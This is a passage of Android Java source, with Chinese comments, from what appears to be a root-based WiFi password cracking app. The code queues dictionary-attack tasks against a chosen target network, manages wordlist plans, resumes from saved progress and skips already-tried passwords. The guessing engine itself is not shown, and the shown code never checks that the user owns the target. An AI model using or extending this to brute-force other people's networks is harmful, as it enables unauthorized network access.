        syncProgressModel(0);
        renderProgressCardState();
        renderQueue();
        syncButtons();
    }

    /**
     * 换了目标后，重新判定「这个目标用什么执行方式」（见 {@link #onTargetPicked}）。
     *
     * <h3>1.9.113：执行方式**跟着目标走**</h3>
     * 旧实现开头是 {@code if (!usePlanMode) return;} —— 判据用的是**上一个目标**
     * 留下的内存标志。于是：
     * <pre>
     *   A 目标启用过计划 → 切到 B 目标（B 也有计划）→ 仍是计划模式  ← 继承对了
     *   A 目标没启用过   → 切到 B 目标（B 启用过）   → 仍是单字典    ← 丢了
     * </pre>
     * 现在以「本目标自己的记录」为唯一判据（{@link Prefs#planModeOn}），
     * 盘上没有对应计划就顺手把这个目标的标志清掉，不留野状态。
     */
    private void revalidatePlanForCurrentTarget() {
        final String key = currentTargetKey();
        final io.github.wlmosv_png.wpaforge.audit.DictPlan p =
                io.github.wlmosv_png.wpaforge.audit.DictPlan.load(
                        io.github.wlmosv_png.wpaforge.audit.DictPlan.fileFor(this, key));
        final boolean want = Prefs.planModeOn(this, key);

        if (p.items.isEmpty()) {
            /* 本目标没有计划：无论记着什么，执行方式都只能是单字典。 */
            if (usePlanMode || want) {
                setPlanModeFlag(false);
                selectedPlan = null;
            }
            updateDictStatus();
            updateConnectDict();
            return;
        }
        if (!want) {
            /* 本目标有计划，但用户没在这里启用过 → 单字典。
             * 只清内存：这是切换目标后的重新判定，不是用户在这个目标上的选择。
             * 不弹 Toast：切目标是高频动作，每次都弹会烦。 */
            if (usePlanMode) clearPlanModeMemory();
        } else if (p.state.isTerminal()) {
            /* 记录着「启用」，可计划已经结束 —— 不再算计划模式（planModeActive 同口径），
             * 但**不清标志**：用户下次进来点「启用这份计划」即可重置重跑。 */
            if (usePlanMode) clearPlanModeMemory();
        } else {
            if (!usePlanMode) setPlanModeFlag(true);
            selectedPlan = p;
        }
        updateDictStatus();
        updateConnectDict();
    }

    /** 破解开始前记下的原网络 SSID，结束后尝试连回 */
    private String wifiBeforeRun = "";
    private long runStartAt = 0;

    private void rememberCurrentWifi() {
        try {
            android.net.wifi.WifiManager wm = (android.net.wifi.WifiManager)
                    getApplicationContext().getSystemService(android.content.Context.WIFI_SERVICE);
            android.net.wifi.WifiInfo info = wm.getConnectionInfo();
            if (info != null && info.getSSID() != null) {
                String cur = info.getSSID();
                if (cur.startsWith("\"") && cur.endsWith("\"")) {
                    cur = cur.substring(1, cur.length() - 1);
                }
                if (!cur.isEmpty() && !cur.contains("unknown")) wifiBeforeRun = cur;
            }
        } catch (Exception ignored) {}
    }

    /**
     * 破解暂停 / 中止 / 结束之后，把 WiFi 恢复到可用状态。
     *
     * <p>旧实现用 {@code cmd wifi connect-network '<ssid>' wpa2} 去重连原网络 ——
     * **那条命令根本没有密码参数**，系统不会认它。所以「恢复」从来没真正生效过，
     * 用户看到的就是「暂停了 WiFi 还断着」。
     *
     * <p>现在的做法分两步，都不需要我们知道原网络密码：
     * <ol>
     *   <li>把最后一次候选在系统里留下的目标配置删掉 —— 否则系统会拿它再试一次错误密码</li>
     *   <li>重启一次 WiFi，让系统按**已保存的凭据**自己回连</li>
     * </ol>
     */
    /**
     * （R11 起**不再动手**）这里原来是 UI 侧的“善后”：删掉目标配置 + 重启 Wi-Fi。
     *
     * <p>为什么必须停用：它会把**服务刚刚恢复好的原配置再删一次**。
     * 任务收尾的恢复已经统一搬到 {@code CrackService.restoreAfterRun()}，
     * 那是唯一有权改目标配置的地方（它还会读回验证并把结论写进日志）。
     * 两处各删一次的结果是：用户看到“已恢复 WiFi”，实际配置已经被删掉了。
     *
     * <p>保留方法只为兼容既有调用点；行为是**完全不动系统状态**。
     */
    private void restoreWifiAfterRun() {
        // 有意为空：恢复由 CrackService 负责（见其 restoreAfterRun / recoverRestore）。
    }

    /**
     * 点击入口的兜底（2026-12-28）：任何 Throwable（含 Error）都不许把进程打死。
     *
     * <p>背景：用户反馈「点开始破解就闪退」。进程级崩溃对用户是黑箱 ——
     * 什么都看不到，也没有任何提示。这里统一兜住，把堆栈写进应用日志
     * （logs/）并给出一句可读提示，用户可据此报障，同时应用不退出。
     *
     * <p>只兜 UI 入口：业务逻辑本身的错误语义（fail-closed 闸门等）不变。
     */
    private void guardedClick(String tag, Runnable action) {
        try {
            action.run();
        } catch (Throwable t) {
            try {
                appendStreamColored(L.s("点击「" + tag + "」时出错：", "Error on click (" )
                        + tag + "): " + t, DANGER);
                appendStream("  " + android.util.Log.getStackTraceString(t));
                io.github.wlmosv_png.wpaforge.App.noteUiError(this, tag, t);
            } catch (Throwable ignored) { }
        }
    }

    private void startConnect() {
        hideResultCard();
        lastRestoreSummary = "";
        finishingNow = false;          // 防上轮异常残留，导致状态一直显示"收尾中"
        ui.removeCallbacks(finishingTick);
        // 2026-11-21：**新任务必须清掉上轮的结论**。
        // 旧实现 lastCrackVerdict 只写不读清，于是开新任务时状态行
        // 可能先显示上一轮的「已证实错误 / 环境错误」—— 那是假信息。
        lastCrackVerdict = null;
        lastCrackGrade = null;
        lastCrackReason = null;
        lastOutcomeLabel = "";
        if (candLabel != null) candLabel.setText(L.s("正在尝试", "TRYING"));
        // 跳过是"看不见的行为"，必须在**界面**上说出来。
        // 用户不看日志的话，3000 条的字典只跑 1200 条只会让他以为坏了。
        if (currentDictSkipped > 0) {
            String msg = L.s("这本字典有 " + currentDictSkipped + " 条你已经跑过，会自动跳过（按网络分开记）",
                    currentDictSkipped + " candidates were already tried on this network "
                            + "and will be skipped");
            Toast.makeText(this, msg, Toast.LENGTH_LONG).show();
            appendStream(msg);
        }
        if (targetNet == null) {
            Toast.makeText(this, L.s("请先选择目标网络", "Select a target network first"), Toast.LENGTH_SHORT).show();
            return;
        }
        // 多字典计划模式：字典来自计划，不要求「当前已加载单本字典」。
        // 计划的目标快照在入队时对齐，无需用户再逐本选字典。
/* 1.9.112：判据统一走 planModeActive()，不再裸用 usePlanMode。
         *
         * 病灶：usePlanMode 一旦置 true 就没有清零路径，计划 STOPPED / DONE_* 之后
         * 它还是 true。于是「显示的是单字典（planModeActive=false）」
         * 与「点开始走的是计划分支（裸 usePlanMode=true）」再次对不上 ——
         * 用户停止计划、选好单字典、点开始，却弹「计划已结束，要重置吗」，
         * 单字典根本没机会跑。同一件事在界面上是一个样、在按钮里是另一个样。
         *
         * 语义：计划**还能跑**才算计划模式；终态计划只是盘上的一份记录，
         * 它的重跑入口在计划管理页的「重置进度（保留字典与顺序）」。 */
        if (!planModeActive()) {
            if (currentDict == null || currentDict.isEmpty()) {
                Toast.makeText(this, L.s("字典为空，请先到审计页加载或生成", "Dictionary is empty — load or generate one in the Audit tab"), Toast.LENGTH_SHORT).show();
                return;
            }
        } else {
            io.github.wlmosv_png.wpaforge.audit.DictPlan p = filePlan();
            if (p == null) {
                Toast.makeText(this, L.s("计划为空，请先到字典管理页建立计划",
                        "Plan is empty — build one in dictionary management first"),
                        Toast.LENGTH_SHORT).show();
                return;
            }
            if (p.state.isTerminal()) {
                /* 1.9.86：终态计划不再只是"拦住"。
                 *
                 * 旧实现只弹一句「计划已结束，请先清理或重选」，用户唯一出路是
                 * 去字典管理页重建计划 —— 而重建会把前面几本的进度全部丢掉。
                 * 现在给一个**保留成员与顺序、只清零进度**的一键入口。 */
                offerRestartTerminalPlan(p);
                return;
            }
            /* 1.9.87（P0）：启动前逐本预检 —— 不可用的本要**说出来**，
             * 一本都不可用就直接拦住，不要让用户点了开始却什么都没发生。 */
            if (!validatePlanBeforeStart(p)) return;
            /* 1.9.99：切换到多字典计划时，把**本目标**的单字典待办作废。
             *
             * 否则那条 fromPlan=false 的任务会先被服务取到，
             * applyPlanOverrides 再把它的字典静默换成计划当前本 ——
             * 用户「我选的是这本字典」和「实际跑的是那本」对不上。
             * 只作废同目标、只作废活动态；不动计划任务、不删条目、不碰别的目标。 */
            int plainStopped = io.github.wlmosv_png.wpaforge.audit.TaskQueue
                    .stopPlainTasksForTarget(this, currentTargetKey());
            if (plainStopped > 0) {
                appendStream(L.s("已作废本目标 " + plainStopped
                                + " 条单字典待办（改用多字典计划，避免两套混跑）",
                        "voided " + plainStopped + " single-dictionary task(s) for this "
                                + "target (switched to the plan)"));
                refreshQueue();
            }
        }

        // B 方案：目标被 forget 过（不在系统已保存列表）且本网络有已试记录时，
        // 先提示是否清空已试记录从头开始；确认（或无需处理）后再走真正入队流程。
        // 计划模式的目标来自计划快照，不走这套「单字典目标 forget」提示。
        if (planModeActive()) {
            startConnectAfterGuards();
        } else {
            // 字典续命：先按内容 SHA 找历史进度（异步算 SHA，避免大字典卡主线程）。
            maybeOfferResumeThenStart();
        }
    }

    /**
     * 启动前对**整个计划**逐本预检（1.9.87）。
     *
     * <h3>为什么必须在 UI 侧也做一遍</h3>
     * 服务端已有 {@code precheckPlanCurrent}，但它发生在**任务已经建好之后**。
     * 对用户来说，那时「开始」已经按下了，界面会闪一下再跳到第 N 本 ——
     * 完全看不出发生过什么。
     *
     * <p>这里在**入队之前**把清单算清楚：
     * <ul>
     *   <li>可执行的本 → 计数；</li>
     *   <li>不可用的本 → 收集「名称 + 原因」；</li>
     *   <li>一本都不可用 → 直接拒绝启动，并把原因逐条列出来；</li>
     *   <li>部分不可用 → 明确告知会跳过哪几本、为什么，然后照常启动。</li>
     * </ul>
     * 这就是任务书要求的「不能静默失败」「必须告诉用户具体是哪一本、为什么」。
     *
     * @return true = 可以启动；false = 已向用户说明原因，不要启动
     */
    private boolean validatePlanBeforeStart(io.github.wlmosv_png.wpaforge.audit.DictPlan p) {
        if (p == null || p.items.isEmpty()) return true;
        io.github.wlmosv_png.wpaforge.audit.AssetStore store =
                io.github.wlmosv_png.wpaforge.audit.AssetStore.load(
                        io.github.wlmosv_png.wpaforge.audit.AssetStore.fileFor(getFilesDir()));

        java.util.List<String> blocked = new java.util.ArrayList<>();
        int usable = 0;
        for (io.github.wlmosv_png.wpaforge.audit.DictPlan.Item it : p.items) {
            java.io.File f = (it.path == null || it.path.isEmpty())
                    ? null : new java.io.File(it.path);
            io.github.wlmosv_png.wpaforge.audit.DictAdmission.Decision d =
                    io.github.wlmosv_png.wpaforge.audit.DictAdmission.checkByName(it.name, f, store);
            if (d.allowed) {
                usable++;
            } else {
                blocked.add("· " + it.name + " —— " + d.reason);
            }
        }

        if (usable == 0) {
            StringBuilder sb = new StringBuilder();
            sb.append(L.s("计划里这 " + p.items.size() + " 本字典都不能执行：\n\n",
                    "None of the " + p.items.size() + " dictionaries in this plan can run:\n\n"));
            for (String b : blocked) sb.append(b).append('\n');
            sb.append(L.s("\n请到「字典管理」处理这些字典，或在计划里把它们移出后再开始。",
                    "\nFix them in Dictionary management, or remove them from the plan, "
                            + "then start again."));
            appendStreamColored(L.s("无法开始：计划内字典全部不可用",
                    "Cannot start: no usable dictionary in the plan"), DANGER);
            io.github.wlmosv_png.wpaforge.ui.NetDialog.info(this,
                    L.s("没有可执行的字典", "No runnable dictionary"), sb.toString());
            return false;
        }

        if (!blocked.isEmpty()) {
            StringBuilder sb = new StringBuilder();
            sb.append(L.s("以下 " + blocked.size() + " 本会被跳过（不参与本次执行）：\n\n",
                    blocked.size() + " dictionaries will be skipped:\n\n"));
            for (String b : blocked) sb.append(b).append('\n');
            sb.append(L.s("\n其余 " + usable + " 本会按计划顺序执行。",
                    "\nThe other " + usable + " will run in plan order."));
            appendStream(L.s("计划预检：跳过 " + blocked.size() + " 本，执行 " + usable + " 本",
                    "preflight: " + blocked.size() + " skipped, " + usable + " will run"));
            for (String b : blocked) appendStream("  " + b);
            Toast.makeText(this, L.s("将跳过 " + blocked.size() + " 本不可用字典（详情见日志）",
                    "Skipping " + blocked.size() + " unusable dictionaries (see log)"),
                    Toast.LENGTH_LONG).show();
        }
        return true;
    }

    /**
     * 终态计划的**一键重新开始**（1.9.86）。
     *
     * <h3>为什么需要它</h3>
     * 计划进入终态（命中 / 全部跑完 / 用户停止）后，{@code startConnect} 会拒绝启动。
     * 旧实现的提示是「请先清理或重选执行方式」，而唯一的清理路径在字典管理页 ——
     * 那条路径会**重建计划**，把成员顺序与已完成进度一起丢掉。
     * 用户明明只想"再跑一遍"，却被迫从头排一次字典。
     *
     * <p>这里给的是 {@code resetProgress()}：成员、顺序、目标快照全部保留，
     * 只把 index / 每本 offset / execOffset / local / skipped 清零，
     * 并作废该计划的残留任务。用户点一下就能重跑，进度语义与「新建」一致。
     */
    private void offerRestartTerminalPlan(
            final io.github.wlmosv_png.wpaforge.audit.DictPlan p) {
        String st = io.github.wlmosv_png.wpaforge.audit.DictPlan.stateLabel(p.state);
        io.github.wlmosv_png.wpaforge.ui.NetDialog d =
                new io.github.wlmosv_png.wpaforge.ui.NetDialog(this,
                        L.s("计划已结束", "Plan finished"),
                        L.f("这个计划已经结束（%s）。\n\n"
                                        + "「重置进度并重跑」会保留 %d 本字典与它们的顺序，"
                                        + "只把每本跑到哪、什么结论清零 —— "
                                        + "已试记录与账本不动（已证实错误的仍会被跳过）。",
                                "This plan already finished (%s).\n\n"
                                        + "\"Reset progress and run again\" keeps the %d dictionaries "
                                        + "and their order, and only clears per-dictionary progress. "
                                        + "Tried records and the ledger are untouched.",
                                st, p.items.size()));
        d.setNegative(L.s("取消", "Cancel"), null);
        d.setPositive(L.s("重置进度并重跑", "Reset and run again"), dd -> {
            p.resetProgress();
            if (!p.save(io.github.wlmosv_png.wpaforge.audit.DictPlan
                    .fileFor(this, currentTargetKey()))) {
                Toast.makeText(this, L.s("重置落盘失败，请重试",
                        "Failed to persist the reset; please retry"), Toast.LENGTH_LONG).show();
                return;
            }
            invalidatePlanCache();
            TaskQueue.stopPlanTasks(this);
            TaskQueue.resetMirror();
            setPlanModeFlag(true);
            selectedPlan = p;
            refreshQueue();
            updateDictStatus();
            updateConnectDict();
            refreshPlanLine();
            Toast.makeText(this, L.s("已重置进度，可重新开始",
                    "Progress reset; ready to start"), Toast.LENGTH_SHORT).show();
        });
        d.show();
    }

    /**
     * 字典续命检查：按**内容身份**（SHA-256）找同一目标上的历史进度。
     *
     * <ul>
     *   <li>内容相同（无论路径是否变）→ 提示「可续命继续」，用户可选续命或从头；</li>
     *   <li>同路径但内容变了 → 明确提示「不继承旧进度」，从第 1 条重跑；</li>
     *   <li>没有历史 → 直接开始。</li>
     * </ul>
     * 续命只影响**本次任务的起始 offset**；过滤账本按目标自动沿用（同一套语义）。
     */
    private void maybeOfferResumeThenStart() {
        pendingResumeOffset = 0;
        pendingDictSha = "";
        final String path = currentDictPath == null ? "" : currentDictPath;
        final String targetKey = currentTargetKey();
        if (path.isEmpty()) {
            maybeOfferClearTriedIfForgotten(this::startConnectAfterGuards);
            return;
        }
        new Thread(() -> {
            String sha = "";
            try {
                sha = io.github.wlmosv_png.wpaforge.audit.DictPlan.sha256Of(new java.io.File(path));
            } catch (Throwable ignored) {}
            final String fsha = sha;
            final int curSize = currentDict == null ? 0 : currentDict.size();
            io.github.wlmosv_png.wpaforge.audit.DictResume.Info info =
                    io.github.wlmosv_png.wpaforge.audit.DictResume.find(
                            TaskQueue.load(this), filePlan(), targetKey, fsha, path);
            final int off = io.github.wlmosv_png.wpaforge.audit.DictResume.offsetFor(info, curSize);
            ui.post(() -> {
                pendingDictSha = fsha;
                if (info.contentChanged) {
                    // 内容变了 —— 不继承，且必须明确告诉用户
                    NetDialog d = new NetDialog(this,
                            L.s("字典内容已变化", "Dictionary content changed"),
                            L.s("这本字典的内容和上次不同（路径相同）。\n"
                                    + "为避免把旧进度套到新内容上，这次从第 1 条重新开始。",
                                    "This dictionary's content differs from last time (same path).\n"
                                            + "To avoid applying old progress to new content, "
                                            + "it restarts from entry 1."));
                    d.setNegative(L.s("知道了", "Got it"), null);
                    d.setPositive(L.s("开始", "Start"),
                            dd -> maybeOfferClearTriedIfForgotten(this::startConnectAfterGuards));
                    d.show();
                    return;
                }
                if (off > 0) {
                    NetDialog d = new NetDialog(this,
                            L.s("可以续命继续", "Resume available"),
                            io.github.wlmosv_png.wpaforge.audit.DictResume.describe(info, curSize)
                                    + L.s("。\n\n续命会沿用原目标的过滤记录（不会重复跑已验证过的候选）。",
                                    ".\n\nResuming reuses this target's filter history "
                                            + "(verified candidates are not retried)."));
                    d.setNegative(L.s("从头开始", "Start over"), dd -> {
                        pendingResumeOffset = 0;
                        maybeOfferClearTriedIfForgotten(this::startConnectAfterGuards);
                    });
                    d.setPositive(L.s("续命继续", "Resume"), dd -> {
                        pendingResumeOffset = off;
                        maybeOfferClearTriedIfForgotten(this::startConnectAfterGuards);
                    });
                    d.show();
                    return;
                }
                maybeOfferClearTriedIfForgotten(this::startConnectAfterGuards);
            });
        }, "wpaforge-resume-probe").start();
    }

    /**
     * startConnect 的入队后半段：守卫全部通过后执行。
     *
     * <p>从 startConnect 拆出来，是为了让「检测目标是否被 forget」这个异步步骤
     * 能在入队前完成——否则检测结果还没回来，任务就已经入队开跑了。
     */
    private void startConnectAfterGuards() {
        /* 「开始」的语义是**用当前目标 + 当前字典重新开始**（1.9.115）。
         *
         * 所以入队前必须作废本目标上一条跑法的活动任务 —— 否则会同时存在
         * 一条 PAUSED（旧的）和一条新的，「继续」与「开始」指向不同任务，
         * 又回到「用户在两个按钮之间猜」的老问题。
         *
         * 这是 1.9.114 交接口径的补齐：换字典会交接，**直接点开始也要交接**。
         * 计划模式例外 —— 那里由 applyPlanOverrides / loadPlanForRun 接管，
         * 计划任务本身就是本次要跑的东西，不能作废。
         */
        if (!planModeActive()) {
            final int dropped = TaskQueue
                    .stopAllLiveTasksForTarget(this, currentTargetKey());
            if (dropped > 0) {
                appendStreamColored(L.f(
                        "已作废本目标 %d 条未完任务（「开始」= 用当前字典重新跑；已试记录保留）",
                        "%d unfinished task(s) voided for this target "
                                + "(Start = run again with the current dictionary; "
                                + "tried records kept)",
                        dropped), ACCENT);
                queueCache.clear();
                queueCache.addAll(TaskQueue.load(this));
                renderQueue();
                renderProgressCardState();
            }
        }

        // 只有 Root 一条通道
        final int mode = Prefs.mode(this);
        RootProber.CheckResult chk = RootProber.check(this);
        if (!chk.ok) {
            connectStreamView.setText("");
            appendStreamColored(L.f("无法开始: %s", "Cannot start: %s", chk.title), DANGER);
            NetDialog d = new NetDialog(this, chk.title, chk.detail);
            d.setNegative(L.s("知道了", "Got it"), null);
            d.show();
            return;
        }

        // 耗时预估：按实测速度算，比固定假设准
        {
            int planned = (currentDict == null || currentDict.isEmpty())
                    ? 0 : currentDict.size();
            String est = Prefs.estimate(this, planned);
            String rate = Prefs.avgRateLabel(this);
            boolean sampled = Prefs.hasRateSample(this);
            appendStream(L.f("模式 %s · 字典 %d 条 · 预计 %s（%s %s 条/秒）",
                    "Mode %s · %d entries · est. %s (%s %s/s)",
                    Prefs.modeLabel(this), planned, est,
                    sampled ? L.s("实测", "measured") : L.s("默认", "default"), rate));
        }

        // 新的一轮：清掉上一轮的候选窗口与命中卡片，别让旧结果看着像新的
        resetCrackHud();

        // 记下原网络，跑完连回去
        rememberCurrentWifi();

        // 如果当前用的是内置生成器（没有落盘文件），**入队前先落地**。
        //
        // 为什么必须这么做：服务进程只认 dictPath。
        // path 为空时它无法重建候选，只能走「候选为空，跳过」——
        // 用户看到的「三种模式点开始都秒结束」就是这个。
        // 落盘后 path 有值，服务端行为与界面显示完全一致，不再依赖
        // 「运行时用同样参数重建」这种脆弱假设。
        if (currentDictPath == null || currentDictPath.isEmpty()) {
            try {
                currentDictPath = persistGeneratedDict();
            } catch (Throwable t) {
                appendStreamColored(L.s("内置字典落地失败: ", "Failed to save generated dictionary: ")
                        + t.getClass().getSimpleName(), DANGER);
            }
        }


        /* 入队前准入 —— 第四道防线（2026-12-05 P0 整改 F-02）。
         *
         * 走到这里说明用户已经点过「开始」。字典可能是：
         *   · 从恢复状态来的（restoreDictIfPossible 直接 applyDict）
         *   · 上次选的、中途被隔离的
         *   · 计划里存的旧路径
         * 任一种都可能已经不是 ACTIVE。这里拒绝并**保留当前字典** ——
         * 用户不该因为点了开始就丢掉手上那本还能用的。
         *
         * <h3>1.9.87 修复（P0）：多字典模式不得用单字典的 currentDictPath 把关</h3>
         * 旧实现无条件检查 {@code currentDictPath}。而多字典模式下这个字段是
         * **上一轮单字典模式留下的残留**（可能是空、也可能是某本已被隔离的旧字典）。
         * 后果：用户排好十几本字典、点开始，却被一句
         * 「当前字典不可用：该字典已隔离」挡住 —— 而那本根本不在本次计划里。
         * 用户反馈的「添加十几本字典后点开始无法启动」正是这条。
         *
         * <p>现在：多字典模式**完全不看 currentDictPath**，改由
         * {@link #validatePlanBeforeStart} 对整个计划做逐本预检；
         * 单字典模式保持原样（它才是 currentDictPath 的语义归属）。
         */
        if (!planModeActive() && currentDictPath != null && !currentDictPath.isEmpty()) {
            java.io.File __cf = new java.io.File(currentDictPath);
            io.github.wlmosv_png.wpaforge.audit.AssetStore __cs =
                    io.github.wlmosv_png.wpaforge.audit.AssetStore.load(
                            io.github.wlmosv_png.wpaforge.audit.AssetStore.fileFor(getFilesDir()));
            io.github.wlmosv_png.wpaforge.audit.DictAdmission.Decision __cd =
                    io.github.wlmosv_png.wpaforge.audit.DictAdmission.checkByName(
                            currentDictName, __cf, __cs);
            if (!__cd.allowed) {
                appendStreamColored(L.s("无法开始：当前字典不可用 —— ",
                                "Cannot start: current dictionary is not usable - ")
                        + __cd.reason, DANGER);
                io.github.wlmosv_png.wpaforge.ui.NetDialog.info(this,
                        L.s("当前字典不可用", "Current dictionary is not usable"),
                        __cd.reason + "\n\n"
                                + L.s("请重新选择一本字典后再开始。",
                                      "Pick another dictionary and try again."));
                return;
            }
        }

        // 入队。crackService 可能还没绑定好（bindService 是异步的），
        // 所以先直接写持久化队列，不依赖服务实例 —— 避免 NPE。
        //
        // 多字典计划模式：不逐本选字典。入队的任务用**计划的目标快照**与
        // **计划当前指向的那本字典**，让服务端既有的 loadPlanForRun 干净接管
        // （目标一致 + 计划未终态 + 计划有成员），之后按计划顺序自动接力。
        final io.github.wlmosv_png.wpaforge.audit.DictPlan planForStart =
                planModeActive() ? filePlan() : null;
        if (planForStart != null && !planForStart.items.isEmpty()
                && !planForStart.state.isTerminal()) {
            final io.github.wlmosv_png.wpaforge.audit.DictPlan sp = planForStart;
            selectedPlan = sp;
            // 计划自带目标快照时用它（bssid/ssid 与计划 targetKey 同源，服务端
            // loadPlanForRun 的目标一致性检查自然通过）；计划还没绑定目标时退回
            // 破解页当前选中的目标 —— 第一次跑计划就是这种情况。
            final io.github.wlmosv_png.wpaforge.core.NetRecord planTarget =
                    (sp.targetBssid != null && !sp.targetBssid.isEmpty())
                            ? sp.toNetRecord() : targetNet;
            io.github.wlmosv_png.wpaforge.audit.DictPlan.Item cur = sp.current();
            final String planDictPath = cur == null || cur.path.isEmpty() ? "" : cur.path;
            final String planDictName = cur == null || cur.name.isEmpty() ? L.s("计划字典", "Plan dictionary") : cur.name;
            // 用 enqueuePlan 标记「来源=计划」：执行侧据此让计划接管，
            // 而不是把这条当成用户单字典任务。
            final TaskQueue.Task t = TaskQueue.enqueuePlan(this, planTarget,
                    planDictPath, planDictName, Prefs.mode(this));
            if (t != null && cur != null && cur.sha256 != null && !cur.sha256.isEmpty()
                    && !cur.sha256.equals(t.dictSha)) {
                t.dictSha = cur.sha256;
                TaskQueue.update(this, t);
            }
            queueCache.clear();
            queueCache.addAll(TaskQueue.load(this));
            renderQueue();

            appendStream(L.s("已加入队列: ", "Added to queue: ") + planTarget.displayName()
                    + L.s("   多字典计划 ", "   plan ") + sp.items.size()
                    + L.s(" 本 · 从「", " dictionaries · from \"") + planDictName
                    + L.s("」开始自动接力", "\" auto-relaying"));
        } else {
            /* useTargetDict / useSmartSort 传 false（2026-12-03，P1-7）。
             *
             * 这两个参数原来是 targetDictEnabled / smartSortEnabled，而它们
             * 恒为 false 且已删除。派生候选的实际路径是**预生成落盘**
             * （deriveFromTarget → saveDictToFile → applyDict），
             * 不靠执行期注入；排序则只有 TargetDictBuilder 的桶序。
             * 传字面量比留一个恒 false 的字段诚实：一眼能看出这里就是关的。 */
            final TaskQueue.Task t = TaskQueue.enqueue(this, targetNet,
                    currentDictPath, currentDictName,
                    false, false, Prefs.mode(this),
                    profileForCurrentTarget().seeds.encode());
            // 续命：继承内容身份与历史 offset（若用户选择续命）
            boolean touched = false;
            if (pendingDictSha != null && !pendingDictSha.isEmpty()
                    && !pendingDictSha.equals(t.dictSha)) {
                t.dictSha = pendingDictSha; touched = true;
            }
            if (pendingResumeOffset > 0 && t.offset < pendingResumeOffset) {
                t.offset = pendingResumeOffset; touched = true;
            }
            /* 记下生成器档位（2026-12-05）。
             *
             * 只在「当前字典来自内置生成器」时写；派生/文件字典留空串，
             * 与旧任务一致（它们本来就不走 quick 重建路径）。
             * 服务端在 dictPath 为空时按这个档位重建，保证 offset 不错位。 */
            if (SRC_GENERIC.equals(currentDictSource) && !"lean".equals(t.genProfile)) {
                t.genProfile = "lean";
                touched = true;
            }
            if (touched) TaskQueue.update(this, t);
            if (pendingResumeOffset > 0) {
                appendStream(L.s("续命：从第 ", "Resume: from entry ") + pendingResumeOffset
                        + L.s(" 条继续（沿用原目标过滤记录）",
                              " (reusing this target's filter history)"));
            }
            pendingResumeOffset = 0;
            queueCache.clear();
            queueCache.addAll(TaskQueue.load(this));
            renderQueue();

            appendStream(L.s("已加入队列: ", "Added to queue: ") + targetNet.displayName()
                    + L.s("   字典 ", "   dictionary ") + currentDictName + "（" + currentDict.size() + L.s(" 条）", " entries)"));
        }
        appendStream(L.s("破解在后台进行，可以切走或锁屏。通知栏能看到进度。", "Cracking runs in the background — you can switch away or lock the screen. Progress shows in the notification."));

        // 启动前台服务（服务自己会读队列并开跑）
        CrackService.start(this);

        // 绑定还没完成时，稍后再同步一次状态
        setRunning(true);
        for (long delay : new long[]{300, 900, 1800}) {
            ui.postDelayed(() -> {
                if (crackService != null) {
                    setRunning(crackService.isWorking());
                    refreshQueue();
                }
            }, delay);
        }
    }

    /**
     * B 方案：目标被 forget（不在系统已保存列表）且本网络有已试记录时，
     * 提示是否清空已试记录从头开始。
     *
     * <p>背景：已试记录（TriedSet）按目标分开、永久保存，与「系统 forget 网络」
     * 完全解耦。用户 forget WiFi 后想重测，已试记录还在，续跑会跳过之前跑过的
     * 密码——若历史版本把正确密码误判成「密码错误」，它已被记进已试集合，
     * 续跑就永久跳过它。这里在入队前主动检测：目标若已不在系统已保存列表，
     * 说明用户大概率 forget 过，给一次「从头重跑」的选择。
     *
     * <p>只在「目标确实 forget 且已试记录非空」时弹；不静默清，也绝不误清
     * （目标还在已保存列表 = 正常续跑，不弹）。
     *
     * @param proceed 检测完成、无需处理（或用户已处理）后继续入队的回调
     */
    private void maybeOfferClearTriedIfForgotten(final Runnable proceed) {
        if (targetNet == null) { proceed.run(); return; }
        final io.github.wlmosv_png.wpaforge.audit.TriedSet tried = triedForCurrentTarget();
        // 没有已试记录，无所谓清不清，直接继续
        if (tried == null || tried.size() == 0) { proceed.run(); return; }

        new Thread(() -> {
            try {
                // 只读检测：目标是否还在系统「已保存网络」列表里
                io.github.wlmosv_png.wpaforge.audit.CrackEngine.ShellChannel sh =
                        new io.github.wlmosv_png.wpaforge.audit.CrackEngine.ShellChannel() {
                            @Override public String exec(String cmd, long timeoutMs) {
                                return io.github.wlmosv_png.wpaforge.audit.RootProber
                                        .exec(null, new String[]{"su", "-c", cmd}, timeoutMs);
                            }
                            @Override public String name() { return "Root"; }
                        };
                String out = sh.exec("cmd wifi list-networks", 5000);
                long id = io.github.wlmosv_png.wpaforge.audit.ListNetworksParser
                        .findNetId(out, targetNet.ssid);
                if (id >= 0) {
                    // 目标还在已保存列表 → 正常续跑，不打扰
                    ui.post(proceed);
                    return;
                }
                // 目标已被 forget，但本网络仍有已试记录 → 询问是否清空
                ui.post(() -> {
                    NetDialog d = new NetDialog(this,
                            L.s("这个网络似乎已被删除/忘记", "This network looks forgotten"),
                            L.s("本网络还记着 ", "This network still has ")
                                    + tried.size()
                                    + L.s(" 条已试记录。\n\n系统里已经找不到这个网络的配置，"
                                          + "可能你已经忘记（删除）了它。\n\n"
                                          + "要继续的话，是否先清空已试记录、从头重新跑？\n"
                                          + "（不清空：之前跑过的密码会被自动跳过）",
                                    " tried records.\n\nIts config is no longer in the system "
                                          + "saved list — you may have forgotten it.\n\n"
                                          + "Clear the tried record and restart from scratch?\n"
                                          + "(if not: already-tried passwords stay skipped)"));
                    d.setDanger(L.s("清空并重新跑", "Clear and restart"), dd -> {
                        boolean ok = io.github.wlmosv_png.wpaforge.audit.TriedSet
                                .deleteFor(this, currentTargetKey());
                        Toast.makeText(this,
                                ok ? L.s("已清空，从头开始", "Cleared, starting fresh")
                                   : L.s("清空失败，仍按原记录继续", "Clear failed, continuing as-is"),
                                Toast.LENGTH_SHORT).show();
                        proceed.run();
                    });
                    d.setNegative(L.s("不清空，继续", "Keep and continue"), dd -> proceed.run());
                    d.show();
                });
            } catch (Throwable t) {
                // 检测失败（shell 不可用等）→ 不阻塞，按原逻辑继续
                ui.post(proceed);
            }
        }, "wpaforge-forgot-check").start();
    }

    /** 秒数转成人话 */
    private static String humanTime(long sec) {
        if (sec < 60) return L.f("%d 秒", "%ds", sec);
        if (sec < 3600) return L.f("%d 分钟", "%d min", sec / 60);
        if (sec < 86400) return (sec / 3600) + " 小时 " + ((sec % 3600) / 60) + " 分钟";
        return (sec / 86400) + " 天 " + ((sec % 86400) / 3600) + " 小时";
    }

    private String formatDuration(long ms) {
        long s = ms / 1000;
        if (s < 60) return s + " 秒";
        long m = s / 60;
        if (m < 60) return m + L.f(" 分 %s 秒", "m %s s", (s % 60));
        return (m / 60) + " 小时 " + (m % 60) + " 分";
    }

    /** 反转候选流的折叠状态 */
    private void toggleStream() {
        streamCollapsed = !streamCollapsed;
        applyStreamHeight();
